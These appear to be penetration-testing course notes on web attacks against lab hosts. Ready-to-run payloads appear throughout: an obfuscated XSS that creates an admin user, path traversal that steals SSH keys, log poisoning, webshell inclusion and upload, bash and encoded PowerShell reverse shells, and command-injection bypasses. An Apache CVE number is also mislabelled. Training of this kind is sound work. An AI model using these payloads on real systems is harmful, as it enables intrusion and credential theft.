| ajaxRequest.open("GET", requestURL, false);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                |                                                  |                      |
| ajaxRequest.send();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |                                                  |                      |
| var nonceMatch = nonceRegex.exec(ajaxRequest.responseText);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                |                                                  |                      |
| var nonce = nonceMatch[1];                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |                                                  |                      |
| ```                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |                                                  |                      |
| *JavaScript code to create user:*                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | Send POST with nonce to create attacker admin    | JS Compress (online) |
| ```javascript                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              |                                                  |                      |
| var params = "action=createuser&_wpnonce_create-user="+nonce+"&user_login=attacker&email=attacker@corp.com&pass1=attackerpass&pass2=attackerpass&role=administrator";                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    |                                                  |                      |
| ajaxRequest = new XMLHttpRequest();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |                                                  |                      |
| ajaxRequest.open("POST", requestURL, true);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                |                                                  |                      |
| ajaxRequest.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         |                                                  |                      |
| ajaxRequest.send(params);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  |                                                  |                      |
| ```                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |                                                  |                      |
| *encoding code:*                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             | Convert JS to char codes for evasion              | Firefox Console      |
| ```javascript                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              |                                                  |                      |
| function encode_to_javascript(string) {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    |                                                  |                      |
| var input = string                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         |                                                  |                      |
| var output = '';                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           |                                                  |                      |
| for(pos = 0; pos < input.length; pos++) {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  |                                                  |                      |
| output += input.charCodeAt(pos);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           |                                                  |                      |
| if(pos != (input.length - 1)) {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            |                                                  |                      |
| output += ",";                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |                                                  |                      |
| }                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          |                                                  |                      |
| }                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          |                                                  |                      |
| return output;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |                                                  |                      |
| }                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          |                                                  |                      |
| let encoded = encode_to_javascript('insert_minified_javascript')                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           |                                                  |                      |
| console.log(encoded)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       |                                                  |                      |
| ```                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |                                                  |                      |
| `curl -i http://offsecwp --user-agent "<script>eval(String.fromCharCode(118,97,114,32,97,106,97,120,82,101,113,117,101,115,116,61,110,101,119,32,88,77,76,72,116,116,112,82,101,113,117,101,115,116,44,114,101,113,117,101,115,116,85,82,76,61,34,47,119,112,45,97,100,109,105,110,47,117,115,101,114,45,110,101,119,46,112,104,112,34,44,110,111,110,99,101,82,101,103,101,120,61,47,115,101,114,34,32,118,97,108,117,101,61,34,40,91,94,34,93,42,63,41,34,47,103,59,97,106,97,120,82,101,113,117,101,115,116,46,111,112,101,110,40,34,71,69,84,34,44,114,101,113,117,101,115,116,85,82,76,44,33,49,41,44,97,106,97,120,82,101,113,117,101,115,116,46,115,101,110,100,40,41,59,118,97,114,32,110,111,110,99,101,77,97,116,99,104,61,110,111,110,99,101,82,101,103,101,120,46,101,120,101,99,40,97,106,97,120,82,101,113,117,101,115,116,46,114,101,115,112,111,110,115,101,84,101,120,116,41,44,110,111,110,99,101,61,110,111,110,99,101,77,97,116,99,104,91,49,93,44,112,97,114,97,109,115,61,34,97,99,116,105,111,110,61,99,114,101,97,116,101,117,115,101,114,38,95,119,112,110,111,110,99,101,95,99,114,101,97,116,101,45,117,115,101,114,61,34,43,110,111,110,99,101,43,34,38,117,115,101,114,95,108,111,103,105,110,61,97,116,116,97,99,107,101,114,38,101,109,97,105,108,61,97,116,116,97,99,107,101,114,64,111,102,102,115,101,99,46,99,111,109,38,112,97,115,115,49,61,97,116,116,97,99,107,101,114,112,97,115,115,38,112,97,115,115,50,61,97,116,116,97,99,107,101,114,112,97,115,115,38,114,111,108,101,61,97,100,109,105,110,105,115,116,114,97,116,111,114,34,59,40,97,106,97,120,82,101,113,117,101,115,116,61,110,101,119,32,88,77,76,72,116,116,112,82,101,113,117,101,115,116,41,46,111,112,101,110,40,34,80,79,83,84,34,44,114,101,113,117,101,115,116,85,82,76,44,33,48,41,44,97,106,97,120,82,101,113,117,101,115,116,46,115,101,116,82,101,113,117,101,115,116,72,101,97,100,101,114,40,34,67,111,110,116,101,110,116,45,84,121,112,101,34,44,34,97,112,112,108,105,99,97,116,105,111,110,47,120,45,119,119,119,45,102,111,114,109,45,117,114,108,101,110,99,111,100,101,100,34,41,44,97,106,97,120,82,101,113,117,101,115,116,46,115,101,110,100,40,112,97,114,97,109,115,41,59))</script>" --proxy 127.0.0.1:8080` | Send XSS encoded payload to store in database  | Kali Linux           |

**additional note:**
- HttpOnly flag on cookies prevents cookie stealing with XSS
- eval() and String.fromCharCode() are used to decode and execute the code
- nonce is used to prevent CSRF but XSS bypasses it

---


## 11.3 Common Web Application Attacks



### 11.3.1 Absolute vs Relative Paths

**Scenario:** Learning the difference between absolute and relative paths in Linux to prepare for a Directory Traversal attack

| Order                                             | Machine/server   | Purpose                                                                       |
| ------------------------------------------------- | ------------ | ------------------------------------------------------------------------- |
| `pwd`                                             | Kali (attacker) | Display the current route `/home/kali`                                              |
| `ls /`                                            | Kali (attacker) | List of filesystem root with absolute path                                         |
| `cat /etc/passwd`                                 | Kali (attacker) | Display file content with absolute path                                            |
| `ls ../`                                          | Kali (attacker) | Return a directory and list `/home`                                         |
| `ls ../../`                                       | Kali (attacker) | return two directories and list `/` (root)                                      |
| `ls ../../etc`                                    | Kali (attacker) | `/etc` content list with relative path                                           |
| `cat ../../etc/passwd`                            | Kali (attacker) | Display `/etc/passwd` with relative path                                          |
| `cat ../../../../../../../../../../../etc/passwd` | Kali (attacker) | Display the contents of the file with a large number of `../` (proving that it does not go beyond the root) |

---

### 11.3.2 Identifying and Exploiting Directory Traversals

**Scenario:** Identification and exploitation of Directory Traversal vulnerability in "Mountain Desserts" application to access sensitive files and SSH

**Problem:** The `page` parameter in the URL may include files without validation.

**Solution:** Use `../` to get out of web root and access system files.

| Order | Machine/server | Purpose |
|-------|-----------|-----|
| `echo "127.0.0.1 localhost" >> /etc/hosts` | Kali (attacker) | Add entry to hosts (in the text as an example) |
| `curl http://mountaindesserts.com/meteor/index.php?page=../../../../../../../../../etc/passwd` | Kali → VM #1 (Mountain Desserts) | Using Directory Traversal to read `/etc/passwd` |
| `curl http://mountaindesserts.com/meteor/index.php?page=../../../../../../../../../home/corp/.ssh/id_rsa` | Kali → VM #1 (Mountain Desserts) | Extract SSH private key of user corp |
| `chmod 400 dt_key` | Kali (attacker) | Restrict private key access for SSH |
| `ssh -i dt_key -p 2222 corp@mountaindesserts.com` | Kali → VM #1 (Mountain Desserts) | SSH connection with stolen key |

---

### 11.3.3 Encoding Special Characters

**Scenario:** Bypassing security filters with URL Encoding in Apache 2.4.49 CVE-2021-43798

**Problem:** Webserver filters block `../`.

**Solution:** Use URL Encoding (`%2e` instead of `.`) to bypass the filter.

| Command                                                                    | Machine/server                   | Purpose                                       |
| -------------------------------------------------------------------------- | ---------------------------- | ----------------------------------------- |
| `curl http://10.10.10.10/cgi-bin/../../../../etc/passwd`                 | Kali → VM #1 (Apache 2.4.49) | Simple Directory Traversal Test - **failed** |
| `curl http://10.10.10.10/cgi-bin/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd` | Kali → VM #1 (Apache 2.4.49) | Successful exploitation with encoded dots          |

---



### 11.3.4 Local File Inclusion (LFI)

**Scenario:** Exploitation of LFI with Log Poisoning technique for Remote Code Execution (RCE)

**Problem:** LFI executes files, not just displays them, but we have no control over the file content.

**Solution:** Poison Apache log with PHP code in User-Agent, then include that log.

| Command                                                                                                        | Machine/server                       | Purpose                                                |
| -------------------------------------------------------------------------------------------------------------- | -------------------------------- | -------------------------------------------------- |
| `curl http://mountaindesserts.com/meteor/index.php?page=../../../../../../../../../var/log/apache2/access.log` | Kali → VM #1 (Mountain Desserts) | Examining the Apache log structure to find controllable fields |
| `nc -nvlp 4444`                                                                                                | Kali (attacker)                     | Start listener to receive reverse shell            |
| `bash -c "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"`                                                        | Sending via Burp → VM #1       | reverse shell command (in the cmd parameter)               |

**Empty space bypass techniques:**

| Technique | Explanation |
|-------|--------|
| `IFS=' '` | Using Internal Field Separator instead of space |
| `%20` | URL Encoding for space |

---

### 11.3.5 PHP Wrappers

**Scenario:** Using PHP Wrappers to read the source code and execute the code without the need for Log Poisoning

**Problem:** PHP files are executed and the source code is not visible; Also need an alternative solution for RCE.

| Command                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | Machine/server   | Purpose                                             |
| ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------ | ----------------------------------------------- |
| `curl http://mountaindesserts.com/meteor/index.php?page=admin.php`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | Kali → VM #1 | Simple LFI test - file is run                 |
| `curl http://mountaindesserts.com/meteor/index.php?page=php://filter/resource=admin.php`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | Kali → VM #1 | include without encoding - still works      |
| `curl http://mountaindesserts.com/meteor/index.php?page=php://filter/convert.base64-encode/resource=admin.php`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     | Kali → VM #1 | Reading base64-encoded source code                   |
| `echo "PCFET0NUWVBFIGh0bWw+CjxodG1sIGxhbmc9ImVuIj4KPGhlYWQ+CiAgICA8bWV0YSBjaGFyc2V0PSJVVEYtOCI+CiAgICA8bWV0YSBuYW1lPSJ2aWV3cG9ydCIgY29udGVudD0id2lkdGg9ZGV2aWNlLXdpZHRoLCBpbml0aWFsLXNjYWxlPTEuMCI+CiAgICA8dGl0bGU+TWFpbnRlbmFuY2U8L3RpdGxlPgo8L2hlYWQ+Cjxib2R5PgogICAgICAgIDw/cGhwIGVjaG8gJzxzcGFuIHN0eWxlPSJjb2xvcjojRjAwO3RleHQtYWxpZ246Y2VudGVyOyI+VGhlIGFkbWluIHBhZ2UgaXMgY3VycmVudGx5IHVuZGVyIG1haW50ZW5hbmNlLic7ID8+Cgo8P3BocAokc2VydmVybmFtZSA9ICJsb2NhbGhvc3QiOwokdXNlcm5hbWUgPSAicm9vdCI7CiRwYXNzd29yZCA9ICJNMDBuSzRrZUNhcmQhMiMiOwoKLy8gQ3JlYXRlIGNvbm5lY3Rpb24KJGNvbm4gPSBuZXcgbXlzcWxpKCRzZXJ2ZXJuYW1lLCAkdXNlcm5hbWUsICRwYXNzd29yZCk7CgovLyBDaGVjayBjb25uZWN0aW9uCmlmICgkY29ubi0+Y29ubmVjdF9lcnJvcikgewogIGRpZSgiQ29ubmVjdGlvbiBmYWlsZWQ6ICIgLiAkY29ubi0+Y29ubmVjdF9lcnJvcik7Cn0KZWNobyAiQ29ubmVjdGVkIHN1Y2Nlc3NmdWxseSI7Cj8+Cgo8L2JvZHk+CjwvaHRtbD4K" \| base64 -d` | Kali (attacker) | Decoding source code and displaying database credentials |
| `curl "http://mountaindesserts.com/meteor/index.php?page=data://text/plain,<?php%20echo%20system('ls');?>"`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | Kali → VM #1 | Run code with data:// wrapper                     |
| `echo -n '<?php echo system($_GET["cmd"]);?>' \| base64`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | Kali (attacker) | Encode payload for data://                |
| `curl "http://mountaindesserts.com/meteor/index.php?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls"`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | Kali → VM #1 | Code execution with data:// and base64                    |

**⚠️ Important note:** `data://` wrapper needs `allow_url_include=On`.

---

### 11.3.6 Remote File Inclusion (RFI)

**Scenario:** Exploitation of RFI to include webshell from the attacker's server

**Problem:** Need to include remote file for stable RCE.

**Solution:** Start local web server and include webshell via HTTP.

| Command                                                                                                    | Machine/server                       | Purpose                                         |
| ---------------------------------------------------------------------------------------------------------- | -------------------------------- | ------------------------------------------- |
| `cat /usr/share/webshells/php/simple-backdoor.php`                                                         | Kali (attacker)                     | Checking webshell content                       |
| `python3 -m http.server 80`                                                                                | Kali (attacker)                     | Setting up web server for serving webshell |
| `curl "http://mountaindesserts.com/meteor/index.php?page=http://10.10.10.10/simple-backdoor.php&cmd=ls"` | Kali → VM #1 (Mountain Desserts) | RFI to execute remote commands           |

---



### 11.3.7 Using Executable Files

**Scenario:** PHP webshell upload to run code on Windows/XAMPP

**Problem:** Filter blocking `.php` files

**Solution:** Use case-insensitivity with `.pHP` extension

| Command                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | Machine/server                                                                                                                                                                                                                                                                                                                                                                                | Purpose                                               |                                    |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------- | ---------------------------------- |
| `echo "this is a test" > test.txt`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                              | Creating a test file for upload                          |                                    |
| `curl http://10.10.10.10/meteor/uploads/simple-backdoor.pHP?cmd=dir`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | Kali → VM #1 (Mountain Desserts Windows)                                                                                                                                                                                                                                                                                                                                                  | Running the dir command through the uploaded webshell        |                                    |
| `pwsh`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                              | Login to PowerShell to encode the reverse shell |                                    |
| `$Text = '$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | %{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 \| Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'` | PowerShell on Kali                                | Complete definition of reverse shell one-liner |
| `$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | PowerShell on Kali                                                                                                                                                                                                                                                                                                                                                                        | Convert to bytes with Unicode encoding                 |                                    |
| `$EncodedText =[Convert]::ToBase64String($Bytes)`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | PowerShell on Kali                                                                                                                                                                                                                                                                                                                                                                        | encode to base64                                  |                                    |
| `$EncodedText`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       | PowerShell on Kali                                                                                                                                                                                                                                                                                                                                                                        | Display full base64 output                           |                                    |
| `exit`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | PowerShell on Kali                                                                                                                                                                                                                                                                                                                                                                        | Exit PowerShell                                |                                    |
| `nc -nvlp 4444`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                              | listener for reverse shell                       |                                    |
| `curl http://10.10.10.10/meteor/uploads/simple-backdoor.pHP?cmd=powershell%20-enc%20JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAGMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADEAMQA5AC4AMwAiACwANAA0ADQANAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==` | Kali → VM #1                                                                                                                                                                                                                                                                                                                                                                              | Complete encoded reverse shell implementation                  |                                    |
| `ls -la /usr/share/webshells`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                              | List of available webshells for different languages       |                                    |

---

### 11.3.8 Using Non-Executable Files

**Scenario:** Unexecutable file upload with Directory Traversal to overwrite `authorized_keys`

**Problem:** The webserver is not PHP and the webshell is not running.

**Solution:** Use path traversal in filename to overwrite root user's SSH authorized_keys file.

| Command                                                                | Machine/server   | Purpose                                      |
| ---------------------------------------------------------------------- | ------------ | ---------------------------------------- |
| `curl http://mountaindesserts.com:8000/index.php`                      | Kali → VM #1 | Test for the existence of index.php - 404                 |
| `curl http://mountaindesserts.com:8000/meteor/index.php`               | Kali → VM #1 | Test another route - 404                      |
| `curl http://mountaindesserts.com:8000/admin.php`                      | Kali → VM #1 | Test admin.php - 404 (confirmation: not PHP)    |
| `ssh-keygen`                                                           | Kali (attacker) | Create SSH keypair                         |
| `Enter file in which to save the key (/home/kali/.ssh/id_rsa): fileup` | Kali (attacker) | Specify the name of the key file                      |
| `Enter passphrase (empty for no passphrase):`                          | Kali (attacker) | Leave the passphrase blank                   |
| `Enter same passphrase again:`                                         | Kali (attacker) | Verify empty passphrase                    |
| `cat fileup.pub > authorized_keys`                                     | Kali (attacker) | Create authorized_keys file with public key |
| `rm ~/.ssh/known_hosts`                                                | Kali (attacker) | Delete the previous host key to avoid errors    |
| `ssh -p 2222 -i fileup root@mountaindesserts.com`                      | Kali → VM #1 | SSH connection with private key - **Success**       |

---



### 11.3.9 OS Command Injection

**Scenario:** Using Command Injection in the form of git clone to execute code in PowerShell

**Problem:** Simple filter that only checks if "git" is in the input.

**Solution:** Use `;` or `&&` for command chaining.

| Command                                                                                                                                                                                                                                          | Machine/server                     | Purpose                                        |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------ | ------------------------------------------ |
| `curl -X POST --data 'Archive=ipconfig' http://10.10.10.10:8000/archive`                                                                                                                                                                      | Kali → VM #1 (Mountain Vaults) | direct command test - **blocked**          |
| `curl -X POST --data 'Archive=git' http://10.10.10.10:8000/archive`                                                                                                                                                                           | Kali → VM #1                   | git only test - **success**                     |
| `curl -X POST --data 'Archive=git version' http://10.10.10.10:8000/archive`                                                                                                                                                                   | Kali → VM #1                   | OS detection (Windows from "windows" in output)   |
| `curl -X POST --data 'Archive=git%3Bipconfig' http://10.10.10.10:8000/archive`                                                                                                                                                                | Kali → VM #1                   | bypass with `;` encoded - **successful**           |
| `curl -X POST --data 'Archive=git%3B(dir%202%3E%261%20*%60%7Cecho%20CMD)%3B%26%3C%23%20rem%20%23%3Eecho%20PowerShell' http://10.10.10.10:8000/archive`                                                                                        | Kali → VM #1                   | Distinguish between PowerShell vs CMD                    |
